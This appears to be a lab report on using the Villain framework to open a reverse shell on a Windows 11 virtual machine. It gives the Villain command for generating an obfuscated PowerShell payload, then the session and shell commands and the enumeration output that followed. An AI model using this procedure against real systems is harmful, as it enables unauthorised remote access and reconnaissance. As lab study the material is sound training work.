# Villain Framework Reverse Shell Report

## ⚙️ Setup Info
- **Payload**: windows/reverse_tcp/powershell
- **LHOST**: 192.168.221.3
- **LPORT**: 8080

## 🔁 Payload Delivery Method
The payload was generated using Villain with the following command:

```bash
generate payload=windows/hoaxshell/powershell_iex lhost=eth1 obfuscate
```
This produced an obfuscated PowerShell payload, which was then executed directly in the target Windows VM's PowerShell console.

After execution, the session was confirmed by running:

```bash
sessions
```
The session ID for the newly established connection was noted, and PowerShell terminal access was obtained using:

```bash
shell 8b5b07-a63f43-6400ef
```

From this interactive shell, the following commands were executed to enumerate the target system:

- `whoami` — Identified the current user.
- `ipconfig` — Retrieved the IP address configuration.
- `hostname` — Captured the machine's hostname.
- `systeminfo` — Collected detailed system information.

## 🖥️ Captured Info
- **Hostname**: Windows-11
- **IP Address**: 192.168.221.4
- **User**: kali

## 🔎 Enumeration Performed
```powershell
> whoami
windows-11\kali

> ipconfig
Windows IP Configuration

Ethernet adapter Ethernet:
   IPv4 Address. . . . . . . . . . . : 10.0.2.15
   Subnet Mask . . . . . . . . . . . : 255.255.255.0
   Default Gateway . . . . . . . . . : 10.0.2.2

Ethernet adapter Ethernet 2:
   IPv4 Address. . . . . . . . . . . : 192.168.221.4
   Subnet Mask . . . . . . . . . . . : 255.255.255.0

> systeminfo
Host Name:                     WINDOWS-11
OS Name:                       Microsoft Windows 11 Home
OS Version:                    10.0.26100 N/A Build 26100
System Manufacturer:           innotek GmbH
System Model:                  VirtualBox
System Type:                   x64-based PC
Processor(s):                  1 Processor(s) Installed.
                               [01]: Intel64 Family 6 Model 186 Stepping 2 GenuineIntel ~2995 Mhz
BIOS Version:                  innotek GmbH VirtualBox, 12/1/2006
Total Physical Memory:         4,078 MB
Available Physical Memory:     1,445 MB
Virtual Memory: Available:     2,785 MB
Network Card(s):               2 NIC(s) Installed.
                               [01]: Intel(R) PRO/1000 MT Desktop Adapter - IP: 10.0.2.15
                               [02]: Intel(R) PRO/1000 MT Desktop Adapter - IP: 192.168.221.4
Virtualization-based security: Not enabled
```
